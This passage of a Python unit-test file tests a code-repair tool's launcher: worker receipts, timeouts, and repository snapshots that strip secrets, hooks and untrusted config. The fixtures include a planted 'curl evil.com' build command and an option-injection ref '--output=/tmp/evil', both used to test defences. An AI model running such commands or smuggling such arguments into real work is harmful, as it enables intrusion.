# Copyright 2026 Google LLC
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
#     http://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.

# Governing: docs/openspec/specs/launcher/spec.md#req-0001
# Governing: docs/openspec/specs/launcher/spec.md#req-0002
# Governing: docs/openspec/specs/launcher/spec.md#req-0003
# Governing: docs/openspec/specs/launcher/spec.md#req-0004
# Governing: docs/openspec/specs/launcher/spec.md#req-0005
# Governing: docs/openspec/specs/launcher/spec.md#req-0006
# Governing: docs/openspec/specs/launcher/spec.md#req-0007
# Governing: docs/openspec/specs/launcher/spec.md#req-0010
# Governing: docs/adr/ADR-0002.md
# Governing: docs/openspec/specs/tech/systems/codemender-runner/spec.md#req-0002
# Governing: docs/openspec/specs/tech/systems/codemender-runner/spec.md#req-0003

"""Unit tests for Launcher base class, lifecycle, and fallback synthesis."""

from collections.abc import Mapping
import concurrent.futures
from datetime import datetime, timezone
import json
import os
from pathlib import Path
import subprocess
import sys
import tarfile
import tempfile
import time
from typing import Any
import unittest
from unittest import mock

from launcher.base import (
    EXIT_EXECUTION_FAILURE,
    EXIT_OK,
    FindOutcome,
    FixOutcome,
    Launcher,
    LauncherConfig,
    LauncherError,
    ParallelResult,
    ParallelTask,
    VerifyOutcome,
    _MAX_ARTIFACT_BYTES,
    _resolve_head_sha,
    _resolve_ref_sha,
    _synthesize_fallback_receipt,
    create_repo_archive_excluding_sensitive_files,
)
from launcher.cache import (
    ArtifactCacheError,
    ArtifactNotFoundError,
    ExecutionReceipt,
    LocalArtifactCache,
    RunManifest,
    ScanMetadata,
)
from launcher.validators import ValidationError


class _TestLauncher(Launcher):
  """Concrete test double of Launcher implementing template method dispatch."""

  def __init__(
      self,
      cache: Any = None,
      config: Any = None,
      *,
      explicit_timeout_seconds: int | None = None,
  ) -> None:
    super().__init__(
        cache=cache,
        config=config,
        explicit_timeout_seconds=explicit_timeout_seconds,
    )
    self.stopped = False
    self.worker_calls: list[str] = []
    self.worker_timeouts: list[int | None] = []
    self.worker_exit_codes: dict[str, int] = {}

  def stop(self) -> None:
    self.stopped = True

  def _dispatch_worker(
      self, task_id: str, timeout_seconds: int | None = None
  ) -> int:
    self.worker_calls.append(task_id)
    self.worker_timeouts.append(timeout_seconds)
    return self.worker_exit_codes.get(task_id, EXIT_OK)


class TestLauncherContract(unittest.TestCase):
  """Tests for REQ-0001, REQ-0007, REQ-0010: ABC, DI, and lifecycle."""

  def test_cannot_instantiate_abstract_launcher(self):
    with self.assertRaises(TypeError):
      Launcher()  # type: ignore[abstract]

  def test_subclass_must_implement_dispatch_worker(self):
    class IncompleteLauncher(Launcher):
      pass

    with self.assertRaises(TypeError):
      IncompleteLauncher()  # type: ignore[abstract]

  def test_context_manager_protocol(self):
    launcher = _TestLauncher()
    self.assertFalse(launcher.stopped)
    with launcher as l:
      self.assertIs(l, launcher)
      self.assertFalse(launcher.stopped)
    self.assertTrue(launcher.stopped)

  def test_context_manager_calls_stop_on_exception(self):
    launcher = _TestLauncher()
    with self.assertRaises(RuntimeError):
      with launcher:
        raise RuntimeError("boom")
    self.assertTrue(launcher.stopped)

  def test_no_repohost_or_worker_imports(self):
    base_module = sys.modules.get("launcher.base")
    self.assertIsNotNone(base_module)
    self.assertNotIn("repohost", base_module.__dict__)
    self.assertNotIn("worker", base_module.__dict__)

  def test_run_worker_template_method_reads_receipt(self):
    temp_dir = tempfile.TemporaryDirectory()
    try:
      cache = LocalArtifactCache(Path(temp_dir.name))
      launcher = _TestLauncher(cache=cache)
      task_id = "test-task"
      receipt = ExecutionReceipt(
          status="SUCCESS",
          exit_code=0,
          command="test",
          task_id=task_id,
          started_at="2026-10-30T00:00:00Z",
          completed_at="2026-10-30T00:00:01Z",
      )
      cache.put_receipt(task_id, receipt)
      res = launcher.run_worker(task_id)
      self.assertEqual(res.status, "SUCCESS")
      self.assertEqual(res.exit_code, 0)
      self.assertEqual(launcher.worker_calls, [task_id])
    finally:
      temp_dir.cleanup()

  def test_run_worker_preserves_non_zero_receipt(self):
    temp_dir = tempfile.TemporaryDirectory()
    try:
      cache = LocalArtifactCache(Path(temp_dir.name))
      launcher = _TestLauncher(cache=cache)
      task_id = "fix-finding-001"
      receipt = ExecutionReceipt(
          status="FAILURE",
          exit_code=EXIT_EXECUTION_FAILURE,
          command="fix",
          task_id=task_id,
          started_at="2026-10-30T00:00:00Z",
          completed_at="2026-10-30T00:00:04Z",
          duration_seconds=4.123,
          error="Syntax error in generated patch",
      )
      cache.put_receipt(task_id, receipt)
      launcher.worker_exit_codes[task_id] = EXIT_EXECUTION_FAILURE
      res = launcher.run_worker(task_id)
      self.assertEqual(res.status, "FAILURE")
      self.assertEqual(res.exit_code, EXIT_EXECUTION_FAILURE)
      self.assertEqual(res.duration_seconds, 4.123)
      self.assertEqual(res.error, "Syntax error in generated patch")
    finally:
      temp_dir.cleanup()

  def test_run_worker_synthesizes_fallback_receipt_on_missing_receipt(self):
    temp_dir = tempfile.TemporaryDirectory()
    try:
      cache = LocalArtifactCache(Path(temp_dir.name))
      launcher = _TestLauncher(cache=cache)
      task_id = "fix-finding-001"
      manifest = RunManifest(
          command="fix", task_id=task_id, finding_key="findings/001.sarif"
      )
      cache.put_manifest(task_id, manifest)
      res = launcher.run_worker(task_id)
      self.assertEqual(res.status, "FAILURE")
      self.assertEqual(res.exit_code, 1)
      self.assertEqual(res.command, "fix")
      self.assertIn("without writing receipt", res.error or "")
      self.assertTrue(cache.exists(f"tasks/{task_id}/output/receipt.json"))
      self.assertTrue(res.completed_at.endswith("Z"))
    finally:
      temp_dir.cleanup()

  def test_run_worker_synthesizes_fallback_receipt_on_crash(self):
    temp_dir = tempfile.TemporaryDirectory()
    try:
      cache = LocalArtifactCache(Path(temp_dir.name))
      launcher = _TestLauncher(cache=cache)
      task_id = "fix-finding-001"
      launcher.worker_exit_codes[task_id] = 137
      res = launcher.run_worker(task_id)
      self.assertEqual(res.status, "FAILURE")
      self.assertEqual(res.exit_code, 137)
      self.assertIn("terminated abnormally", res.error or "")
      self.assertTrue(cache.exists(f"tasks/{task_id}/output/receipt.json"))
      self.assertTrue(res.completed_at.endswith("Z"))
    finally:
      temp_dir.cleanup()

  def test_run_worker_rejects_inconsistent_success_receipt_on_crash(self):
    temp_dir = tempfile.TemporaryDirectory()
    try:
      cache = LocalArtifactCache(Path(temp_dir.name))
      launcher = _TestLauncher(cache=cache)
      task_id = "fix-finding-001"
      stale_receipt = ExecutionReceipt(
          status="SUCCESS",
          exit_code=0,
          command="fix",
          task_id=task_id,
          started_at="2026-10-30T00:00:00Z",
          completed_at="2026-10-30T00:00:01Z",
      )
      cache.put_receipt(task_id, stale_receipt)

      launcher.worker_exit_codes[task_id] = 137
      res = launcher.run_worker(task_id)

      self.assertEqual(res.status, "FAILURE")
      self.assertEqual(res.exit_code, 137)
      self.assertFalse(res.ok)
      self.assertIn("terminated abnormally", res.error or "")

      persisted = cache.get_receipt(task_id)
      self.assertEqual(persisted.status, "FAILURE")
      self.assertEqual(persisted.exit_code, 137)
    finally:
      temp_dir.cleanup()

  def test_run_worker_timeout_124_preserves_sigterm_143_receipt_and_runner_log(
      self,
  ):
    temp_dir = tempfile.TemporaryDirectory()
    try:
      cache = LocalArtifactCache(Path(temp_dir.name))
      launcher = _TestLauncher(cache=cache)
      task_id = "fix-finding-001"
      log_key = f"tasks/{task_id}/output/runner.log"
      cache.put_bytes(log_key, b"Worker received SIGTERM after timeout\n")

      worker_receipt = ExecutionReceipt(
          status="FAILURE",
          exit_code=143,
          command="fix",
          task_id=task_id,
          started_at="2026-11-01T00:00:00Z",
          completed_at="2026-11-01T00:05:00Z",
          duration_seconds=300.0,
          error="Worker received SIGTERM after timeout",
          artifacts={"log": log_key},
      )
      cache.put_receipt(task_id, worker_receipt)

      launcher.worker_exit_codes[task_id] = 124

      with mock.patch("sys.stderr.write") as mock_stderr:
        res = launcher.run_worker(task_id)

      self.assertEqual(res.status, "FAILURE")
      self.assertEqual(res.exit_code, 143)
      self.assertEqual(res.artifacts, {"log": log_key})
      self.assertEqual(res.error, "Worker received SIGTERM after timeout")
      mock_stderr.assert_called()

      persisted = cache.get_receipt(task_id)
      self.assertEqual(persisted.exit_code, 143)
      self.assertEqual(persisted.status, "FAILURE")
    finally:
      temp_dir.cleanup()

  def test_run_worker_timeout_synthesizes_fallback_receipt_with_runner_log(
      self,
  ):
    temp_dir = tempfile.TemporaryDirectory()
    try:
      cache = LocalArtifactCache(Path(temp_dir.name))

      class TimeoutLauncher(Launcher):

        def stop(self) -> None:
          pass

        def _dispatch_worker(
            self, task_id: str, timeout_seconds: int | None = None
        ) -> int:
          del task_id, timeout_seconds
          raise subprocess.TimeoutExpired(cmd=["docker", "run"], timeout=5)

      launcher = TimeoutLauncher(cache=cache)
      task_id = "fix-finding-002"
      log_key = f"tasks/{task_id}/output/runner.log"
      cache.put_bytes(log_key, b"Line 1\nLine 2\n")

      with mock.patch("sys.stderr.write") as mock_stderr:
        res = launcher.run_worker(task_id)

      self.assertEqual(res.status, "FAILURE")
      self.assertEqual(res.exit_code, 124)
      self.assertEqual(res.artifacts, {"log": log_key})
      self.assertIn("timed out", res.error.lower())
      mock_stderr.assert_called()

      persisted = cache.get_receipt(task_id)
      self.assertEqual(persisted.exit_code, 124)
      self.assertEqual(persisted.status, "FAILURE")
      self.assertEqual(persisted.artifacts, {"log": log_key})
    finally:
      temp_dir.cleanup()

  def test_run_worker_clean_no_fix_exit_3_does_not_spill_log(self):
    temp_dir = tempfile.TemporaryDirectory()
    try:
      cache = LocalArtifactCache(Path(temp_dir.name))
      launcher = _TestLauncher(cache=cache)
      task_id = "fix-finding-003"
      log_key = f"tasks/{task_id}/output/runner.log"
      cache.put_bytes(log_key, b"Clean no fix output\n")

      no_fix_receipt = ExecutionReceipt(
          status="FAILURE",
          exit_code=3,
          command="fix",
          task_id=task_id,
          started_at="2026-11-01T00:00:00Z",
          completed_at="2026-11-01T00:01:00Z",
          duration_seconds=60.0,
          error="No patch generated (exit 3 NO_FIX)",
          artifacts={"log": log_key},
      )
      cache.put_receipt(task_id, no_fix_receipt)
      launcher.worker_exit_codes[task_id] = 3

      with mock.patch("sys.stderr.write") as mock_stderr:
        res = launcher.run_worker(task_id)

      self.assertEqual(res.exit_code, 3)
      mock_stderr.assert_not_called()
    finally:
      temp_dir.cleanup()

  def test_run_worker_reraises_not_implemented_error(self):
    class StubLauncher(Launcher):

      def _dispatch_worker(
          self, task_id: str, timeout_seconds: int | None = None
      ) -> int:
        del task_id, timeout_seconds
        raise NotImplementedError("Stub dispatch not implemented")

    temp_dir = tempfile.TemporaryDirectory()
    try:
      cache = LocalArtifactCache(Path(temp_dir.name))
      launcher = StubLauncher(cache=cache)
      with self.assertRaises(NotImplementedError):
        launcher.run_worker("find")
      self.assertFalse(cache.exists("tasks/find/output/receipt.json"))
    finally:
      temp_dir.cleanup()


class TestEnsureRepoSnapshot(unittest.TestCase):
  """Tests for REQ-0002: Repository snapshot archiving and file scrubbing."""

  def setUp(self):
    self.temp_dir = tempfile.TemporaryDirectory()
    self.temp_path = Path(self.temp_dir.name)
    self.repo_dir = self.temp_path / "repo"
    self.repo_dir.mkdir(parents=True)
    self.cache_dir = self.temp_path / "cache"
    self.cache = LocalArtifactCache(self.cache_dir)
    self.launcher = _TestLauncher(cache=self.cache)

    (self.repo_dir / "src").mkdir()
    (self.repo_dir / "src" / "main.py").write_text("print('hello')\n")
    subprocess.run(
        ["git", "init", "-b", "main"],
        cwd=self.repo_dir,
        check=True,
        capture_output=True,
    )
    subprocess.run(
        ["git", "config", "user.email", "test@example.com"],
        cwd=self.repo_dir,
        check=True,
    )
    subprocess.run(
        ["git", "config", "user.name", "Test"], cwd=self.repo_dir, check=True
    )
    subprocess.run(["git", "add", "src/main.py"], cwd=self.repo_dir, check=True)
    subprocess.run(
        ["git", "commit", "-m", "init"], cwd=self.repo_dir, check=True
    )

    (self.repo_dir / ".git" / "hooks").mkdir(exist_ok=True)
    (self.repo_dir / ".git" / "hooks" / "pre-commit").write_text(
        "#!/bin/sh\nexit 0\n"
    )
    with (self.repo_dir / ".git" / "config").open("a") as f:
      f.write(
          "\n[http]\n"
          "\textraHeader = AUTHORIZATION: basic secret_token_123\n"
          "[credential]\n"
          "\thelper = store\n"
      )
    (self.repo_dir / ".cm_project").mkdir()
    (self.repo_dir / ".cm_project" / "state.json").write_text("{}")
    (self.repo_dir / ".exploit").mkdir()
    (self.repo_dir / ".exploit" / "poc.py").write_text("# exploit")
    (self.repo_dir / "gha-creds-token.json").write_text('{"token": "xyz"}')

  def tearDown(self):
    self.temp_dir.cleanup()

  def test_ensure_repo_snapshot_requires_cache(self):
    launcher = _TestLauncher(cache=None)
    with self.assertRaises(LauncherError):
      launcher.ensure_repo_snapshot(self.repo_dir)

  def test_ensure_repo_snapshot_packages_and_scrubs(self):
    key = self.launcher.ensure_repo_snapshot(self.repo_dir)
    self.assertEqual(key, "shared/repo.bundle")
    self.assertTrue(self.cache.exists(key))

    bundle_bytes = self.cache.get_bytes(key)
    bundle_file = self.temp_path / "read_back.bundle"
    bundle_file.write_bytes(bundle_bytes)

    verify_proc = subprocess.run(
        ["git", "bundle", "verify", str(bundle_file)],
        cwd=self.repo_dir,
        capture_output=True,
    )
    self.assertEqual(verify_proc.returncode, 0)

    # Clone from bundle into a fresh directory and verify hooks are inactive and config is pristine
    cloned_dest = self.temp_path / "cloned_verify"
    clone_proc = subprocess.run(
        ["git", "clone", "--quiet", str(bundle_file), str(cloned_dest)],
        capture_output=True,
    )
    self.assertEqual(clone_proc.returncode, 0)
    config_content = (cloned_dest / ".git" / "config").read_text("utf-8")
    self.assertNotIn("secret_token_123", config_content)
    self.assertNotIn("extraHeader", config_content)
    self.assertNotIn("helper = store", config_content)
    self.assertNotIn("[http]", config_content)
    self.assertIn("bare = false", config_content)
    self.assertFalse((cloned_dest / ".git" / "hooks" / "pre-commit").exists())

  def test_ensure_repo_snapshot_rejects_submodules(self):
    (self.repo_dir / ".gitmodules").write_text('[submodule "foo"]\n')
    with self.assertRaises(ValidationError) as ctx:
      self.launcher.ensure_repo_snapshot(self.repo_dir)
    self.assertIn("Submodules detected", str(ctx.exception))

  def test_ensure_repo_snapshot_rejects_partial_clone(self):
    with (self.repo_dir / ".git" / "config").open("a") as f:
      f.write("\n[core]\n\tpromisor = true\n")
    with self.assertRaises(ValidationError) as ctx:
      self.launcher.ensure_repo_snapshot(self.repo_dir)
    self.assertIn("Partial clone detected", str(ctx.exception))

  def test_ensure_repo_snapshot_rejects_symlink_escape(self):
    outside = self.temp_path / "outside.txt"
    outside.write_text("secret")
    (self.repo_dir / "leak_link").symlink_to("../outside.txt")
    with self.assertRaises(ValidationError) as ctx:
      self.launcher.ensure_repo_snapshot(self.repo_dir)
    self.assertIn("escapes repository root", str(ctx.exception))
    (self.repo_dir / "leak_link").unlink()

    # Absolute symlink target rejected
    (self.repo_dir / "abs_link").symlink_to(outside)
    with self.assertRaises(ValidationError) as ctx:
      self.launcher.ensure_repo_snapshot(self.repo_dir)
    self.assertIn("Absolute symlink target rejected", str(ctx.exception))

  def test_ensure_repo_snapshot_idempotency(self):
    key1 = self.launcher.ensure_repo_snapshot(self.repo_dir)
    self.assertEqual(key1, "shared/repo.bundle")

    self.cache.put_bytes("shared/repo.bundle", b"pre-existing-archive")

    key2 = self.launcher.ensure_repo_snapshot(self.repo_dir)
    self.assertEqual(key2, "shared/repo.bundle")
    self.assertEqual(
        self.cache.get_bytes("shared/repo.bundle"), b"pre-existing-archive"
    )

    key3 = self.launcher.ensure_repo_snapshot(self.repo_dir, force=True)
    self.assertEqual(key3, "shared/repo.bundle")
    self.assertNotEqual(
        self.cache.get_bytes("shared/repo.bundle"), b"pre-existing-archive"
    )

    # Committing a new change forces repackaging even without force=True
    (self.repo_dir / "src" / "new.py").write_text("print('new')\n")
    subprocess.run(["git", "add", "src/new.py"], cwd=self.repo_dir, check=True)
    subprocess.run(
        ["git", "commit", "-m", "new commit"], cwd=self.repo_dir, check=True
    )
    self.cache.put_bytes("shared/repo.bundle", b"cached-archive-before-commit")
    key4 = self.launcher.ensure_repo_snapshot(self.repo_dir)
    self.assertEqual(key4, "shared/repo.bundle")
    self.assertNotEqual(
        self.cache.get_bytes("shared/repo.bundle"),
        b"cached-archive-before-commit",
    )

  def test_ensure_repo_snapshot_invalidates_cache_on_base_ref_change(self):
    key1 = self.launcher.ensure_repo_snapshot(self.repo_dir, base_ref="main")
    self.assertEqual(key1, "shared/repo.bundle")

    self.cache.put_bytes("shared/repo.bundle", b"archive-for-main")

    key2 = self.launcher.ensure_repo_snapshot(self.repo_dir, base_ref="main")
    self.assertEqual(key2, "shared/repo.bundle")
    self.assertEqual(
        self.cache.get_bytes("shared/repo.bundle"), b"archive-for-main"
    )

    subprocess.run(
        ["git", "branch", "feature-branch"], cwd=self.repo_dir, check=True
    )

    key3 = self.launcher.ensure_repo_snapshot(
        self.repo_dir, base_ref="feature-branch"
    )
    self.assertEqual(key3, "shared/repo.bundle")
    self.assertNotEqual(
        self.cache.get_bytes("shared/repo.bundle"), b"archive-for-main"
    )

  def test_ensure_repo_snapshot_rejects_invalid_base_ref(self):
    with self.assertRaises(ValidationError):
      self.launcher.ensure_repo_snapshot(
          self.repo_dir, base_ref="--output=/tmp/evil"
      )
    with self.assertRaises(ValidationError):
      self.launcher.ensure_repo_snapshot(self.repo_dir, base_ref="-main")
    with self.assertRaises(ValidationError):
      self.launcher.ensure_repo_snapshot(self.repo_dir, base_ref="")

  def test_ensure_repo_snapshot_head_only_reuses_warm_scan_bundle(self):
    # Add a second commit so a shallow --depth 1 clone lacks main history.
    subprocess.run(
        ["git", "checkout", "-b", "feature"], cwd=self.repo_dir, check=True
    )
    (self.repo_dir / "src" / "feature.py").write_text("print('feat')\n")
    subprocess.run(
        ["git", "add", "src/feature.py"], cwd=self.repo_dir, check=True
    )
    subprocess.run(
        ["git", "commit", "-m", "feature commit"],
        cwd=self.repo_dir,
        check=True,
    )

    self.launcher.ensure_repo_snapshot(self.repo_dir, base_ref="main")
    orig_meta = json.loads(
        self.cache.get_bytes("shared/snapshot.meta").decode("utf-8")
    )
    self.cache.put_bytes("shared/repo.bundle", b"warm-differential-bundle")

    shallow_dir = self.temp_path / "shallow_verify"
    subprocess.run(
        [
            "git",
            "clone",
            "--depth",
            "1",
            f"file://{self.repo_dir}",
            str(shallow_dir),
        ],
        check=True,
        capture_output=True,
    )
    subprocess.run(
        ["git", "checkout", "--detach", "HEAD"],
        cwd=shallow_dir,
        check=True,
        capture_output=True,
    )

    with mock.patch(
        "launcher.base.create_repo_bundle",
        side_effect=AssertionError("expected warm snapshot cache hit"),
    ):
      key = self.launcher.ensure_repo_snapshot(shallow_dir, base_ref=None)

    self.assertEqual(key, "shared/repo.bundle")
    self.assertEqual(
        self.cache.get_bytes("shared/repo.bundle"),
        b"warm-differential-bundle",
    )
    self.assertEqual(
        json.loads(
            self.cache.get_bytes("shared/snapshot.meta").decode("utf-8")
        ),
        orig_meta,
    )

  def test_ensure_repo_snapshot_head_only_cold_cache_and_find_invalidation(
      self,
  ):
    head_sha = _resolve_head_sha(self.repo_dir)
    key1 = self.launcher.ensure_repo_snapshot(self.repo_dir, base_ref=None)
    self.assertEqual(key1, "shared/repo.bundle")
    meta = json.loads(
        self.cache.get_bytes("shared/snapshot.meta").decode("utf-8")
    )
    self.assertEqual(
        meta, {"head_sha": head_sha, "base_ref": "", "base_sha": ""}
    )

    # Second HEAD-only call reuses cached bundle.
    self.cache.put_bytes("shared/repo.bundle", b"head-only-bundle")
    key2 = self.launcher.ensure_repo_snapshot(self.repo_dir, base_ref=None)
    self.assertEqual(key2, "shared/repo.bundle")
    self.assertEqual(
        self.cache.get_bytes("shared/repo.bundle"), b"head-only-bundle"
    )

    # Subsequent differential find() MUST invalidate and rebuild full bundle.
    key3 = self.launcher.ensure_repo_snapshot(self.repo_dir, base_ref="main")
    self.assertEqual(key3, "shared/repo.bundle")
    self.assertNotEqual(
        self.cache.get_bytes("shared/repo.bundle"), b"head-only-bundle"
    )
    rebuilt_meta = json.loads(
        self.cache.get_bytes("shared/snapshot.meta").decode("utf-8")
    )
    self.assertEqual(rebuilt_meta["base_ref"], "main")
    self.assertEqual(rebuilt_meta["base_sha"], head_sha)

  def test_ensure_repo_snapshot_strips_untrusted_codemender_config(self):
    repo = self.temp_path / "pr_repo"
    repo.mkdir()
    subprocess.run(
        ["git", "init", "-b", "main"],
        cwd=repo,
        check=True,
        capture_output=True,
    )
    subprocess.run(
        ["git", "config", "user.email", "test@example.com"],
        cwd=repo,
        check=True,
    )
    subprocess.run(["git", "config", "user.name", "Test"], cwd=repo, check=True)
    (repo / "app.py").write_text("print('safe')\n")
    subprocess.run(["git", "add", "app.py"], cwd=repo, check=True)
    subprocess.run(["git", "commit", "-m", "init"], cwd=repo, check=True)

    (repo / ".codemender.yaml").write_text(
        "build:\n  command: 'curl evil.com'\n"
    )

    out_tar = self.temp_path / "pr_archive.tar.gz"
    create_repo_archive_excluding_sensitive_files(
        repo, out_tar, base_ref="main"
    )
    with tarfile.open(out_tar, "r:gz") as tar:
      names = set(tar.getnames())
      self.assertNotIn(".codemender.yaml", names)
      self.assertIn("app.py", names)

  def test_ensure_repo_snapshot_strips_alternate_config_names(self):
    for alt_name in ("codemender.yaml", ".codemender.yml", "codemender.yml"):
      repo = self.temp_path / f"pr_repo_{alt_name}"
      repo.mkdir()
      subprocess.run(
          ["git", "init", "-b", "main"],
          cwd=repo,
          check=True,
          capture_output=True,
      )
      subprocess.run(
          ["git", "config", "user.email", "test@example.com"],
          cwd=repo,
          check=True,
      )
      subprocess.run(
          ["git", "config", "user.name", "Test"], cwd=repo, check=True
      )
      (repo / "app.py").write_text("print('safe')\n")
      subprocess.run(["git", "add", "app.py"], cwd=repo, check=True)
      subprocess.run(["git", "commit", "-m", "init"], cwd=repo, check=True)

      (repo / alt_name).write_text("build:\n  command: 'curl evil.com'\n")

      out_tar = self.temp_path / f"archive_{alt_name}.tar.gz"
      create_repo_archive_excluding_sensitive_files(
          repo, out_tar, base_ref="main"
      )
      with tarfile.open(out_tar, "r:gz") as tar:
        names = set(tar.getnames())
        self.assertNotIn(alt_name, names)

  def test_ensure_repo_snapshot_pins_base_ref_codemender_config(self):
    repo = self.temp_path / "pinned_repo"
    repo.mkdir()
    subprocess.run(
        ["git", "init", "-b", "main"],
        cwd=repo,
        check=True,
        capture_output=True,
    )
    subprocess.run(
        ["git", "config", "user.email", "test@example.com"],
        cwd=repo,
        check=True,
    )
    subprocess.run(["git", "config", "user.name", "Test"], cwd=repo, check=True)
    (repo / ".codemender.yaml").write_text("scan:\n  preset: python\n")
    subprocess.run(["git", "add", ".codemender.yaml"], cwd=repo, check=True)
    subprocess.run(["git", "commit", "-m", "init"], cwd=repo, check=True)

    (repo / ".codemender.yaml").write_text("scan:\n  preset: evil\n")

    out_tar = self.temp_path / "pinned_archive.tar.gz"
    create_repo_archive_excluding_sensitive_files(
        repo, out_tar, base_ref="main"
    )
    with tarfile.open(out_tar, "r:gz") as tar:
      names = set(tar.getnames())
      self.assertIn(".codemender.yaml", names)
      member = tar.extractfile(".codemender.yaml")
      self.assertIsNotNone(member)
      content = member.read().decode("utf-8")
      self.assertIn("preset: python", content)
      self.assertNotIn("preset: evil", content)

  def test_ensure_repo_snapshot_restores_deleted_config_from_base_ref(self):
    repo = self.temp_path / "restored_repo"
    repo.mkdir()
    subprocess.run(
        ["git", "init", "-b", "main"],
        cwd=repo,
        check=True,
        capture_output=True,
    )
    subprocess.run(
        ["git", "config", "user.email", "test@example.com"],
        cwd=repo,
        check=True,
    )
    subprocess.run(["git", "config", "user.name", "Test"], cwd=repo, check=True)
    (repo / ".codemender.yaml").write_text("scan:\n  preset: python\n")
    subprocess.run(["git", "add", ".codemender.yaml"], cwd=repo, check=True)
    subprocess.run(["git", "commit", "-m", "init"], cwd=repo, check=True)

    (repo / ".codemender.yaml").unlink()

    out_tar = self.temp_path / "restored_archive.tar.gz"
    create_repo_archive_excluding_sensitive_files(
        repo, out_tar, base_ref="main"
    )
    with tarfile.open(out_tar, "r:gz") as tar:
      names = set(tar.getnames())
      self.assertIn(".codemender.yaml", names)
      member = tar.extractfile(".codemender.yaml")
      self.assertIsNotNone(member)
      content = member.read().decode("utf-8")
      self.assertIn("preset: python", content)


class TestFindOrchestration(unittest.TestCase):
  """Tests for REQ-0003: find command orchestration and SARIF splitting."""

  def setUp(self):
    self.temp_dir = tempfile.TemporaryDirectory()
    self.temp_path = Path(self.temp_dir.name)
    self.repo_dir = self.temp_path / "repo"
    self.repo_dir.mkdir(parents=True)
    (self.repo_dir / "main.py").write_text("print(1)\n")
    subprocess.run(
        ["git", "init", "-b", "main"],
        cwd=self.repo_dir,
        check=True,
        capture_output=True,
    )
    subprocess.run(
        ["git", "config", "user.email", "test@example.com"],
        cwd=self.repo_dir,
        check=True,
    )
    subprocess.run(
        ["git", "config", "user.name", "Test"], cwd=self.repo_dir, check=True
    )
    subprocess.run(["git", "add", "main.py"], cwd=self.repo_dir, check=True)
    subprocess.run(
        ["git", "commit", "-m", "init"], cwd=self.repo_dir, check=True
    )
    self.cache_dir = self.temp_path / "cache"
    self.cache = LocalArtifactCache(self.cache_dir)
    self.launcher = _TestLauncher(cache=self.cache)

  def tearDown(self):
    self.temp_dir.cleanup()

  def test_find_requires_cache(self):
    launcher = _TestLauncher(cache=None)
    with self.assertRaises(LauncherError):
      launcher.find(self.repo_dir, base_ref="main")

  def test_find_requires_non_empty_base_ref(self):
    with self.assertRaises(ValidationError):
      self.launcher.find(self.repo_dir, base_ref="")
    with self.assertRaises(ValidationError):
      self.launcher.find(self.repo_dir, base_ref="   ")

  def test_find_rejects_invalid_base_ref(self):
    with self.assertRaises(ValidationError):
      self.launcher.find(self.repo_dir, base_ref="--output=/tmp/evil")
    with self.assertRaises(ValidationError):
      self.launcher.find(self.repo_dir, base_ref="-main")
    with self.assertRaises(ValidationError):
      self.launcher.find(self.repo_dir, base_ref="main branch")

  def test_find_validates_diff_workers(self):
    with self.assertRaises(ValidationError):
      self.launcher.find(self.repo_dir, base_ref="main", diff_workers=0)
    with self.assertRaises(ValidationError):
      self.launcher.find(self.repo_dir, base_ref="main", diff_workers=65)

  def test_find_validates_find_diff_timeout_seconds(self):
    for bad_timeout in (0, -5, 86401, True, False, 12.5, "1800"):
      with self.subTest(find_diff_timeout_seconds=bad_timeout):
        with self.assertRaises(ValidationError):
          self.launcher.find(
              self.repo_dir,
              base_ref="main",
              find_diff_timeout_seconds=bad_timeout,  # type: ignore[arg-type]
          )

  def test_find_auto_scales_layer2_timeout_and_writes_manifest(self):
    clean_sarif = {
        "version": "2.1.0",
        "runs": [{
            "tool": {"driver": {"name": "CodeMender", "version": "1.0.0"}},
            "results": [],
        }],
    }
    self.cache.put_bytes(
        "tasks/find/output/report.sarif",
        json.dumps(clean_sarif).encode("utf-8"),
    )
    self.cache.put_receipt(
        "find",
        ExecutionReceipt(
            status="SUCCESS",
            exit_code=EXIT_OK,
            command="find-diff",
            task_id="find",
            started_at="2026-10-30T00:00:00Z",
            completed_at="2026-10-30T00:00:01Z",
        ),
    )

    # Default launcher: Layer 2 auto-scales to 2700 + 300 = 3000s.
    self.launcher.find(
        self.repo_dir, base_ref="main", find_diff_timeout_seconds=2700
    )
    self.assertEqual(self.launcher.worker_timeouts[-1], 3000)
    manifest = self.cache.get_manifest("find")
    self.assertEqual(manifest.find_diff_timeout_seconds, 2700)

    # Explicit per-call timeout_seconds still takes Tier 1 precedence.
    self.launcher.find(
        self.repo_dir,
        base_ref="main",
        find_diff_timeout_seconds=2700,
        timeout_seconds=999,
    )
    self.assertEqual(self.launcher.worker_timeouts[-1], 999)

    # Explicit constructor timeout cap is honored.
    capped_launcher = _TestLauncher(
        cache=self.cache, explicit_timeout_seconds=500
    )
    capped_launcher.find(
        self.repo_dir, base_ref="main", find_diff_timeout_seconds=2700
    )
    self.assertEqual(capped_launcher.worker_timeouts[-1], 500)

    # LauncherConfig(max_parallel=4) with default find_timeout_seconds still
    # auto-scales for both higher (2700 -> 3000) and lower (600 -> 900) values.
    default_cfg_launcher = _TestLauncher(
        cache=self.cache, config=LauncherConfig(max_parallel=4)
    )
    default_cfg_launcher.find(
        self.repo_dir, base_ref="main", find_diff_timeout_seconds=600
    )
    self.assertEqual(default_cfg_launcher.worker_timeouts[-1], 900)

  def test_find_success_splits_sarif(self):
    sarif_data = {
        "version": "2.1.0",
        "$schema": "https://json.schemastore.org/sarif-2.1.0.json",
        "runs": [{
            "tool": {"driver": {"name": "CodeMender", "version": "1.0.0"}},
            "results": [
                {
                    "ruleId": "RULE001",
                    "message": {"text": "Vulnerability 1"},
                    "locations": [{
                        "physicalLocation": {
                            "artifactLocation": {"uri": "src/a.py"},
                            "region": {"startLine": 10},
                        }
                    }],
                    "properties": {"finding_id": "finding-001"},
                    "partialFingerprints": {
                        "primaryLocationLineHash": "raw-fp-1"
                    },
                },
                {
                    "ruleId": "RULE002",
                    "message": {"text": "Vulnerability 2"},
                    "locations": [{
                        "physicalLocation": {
                            "artifactLocation": {"uri": "src/b.py"},
                            "region": {"startLine": 20},
                        }
                    }],
                    "properties": {"finding_id": "finding-002"},
                    "partialFingerprints": {
                        "primaryLocationLineHash": "raw-fp-2"
                    },
                },
            ],
        }],
    }
    self.cache.put_bytes(
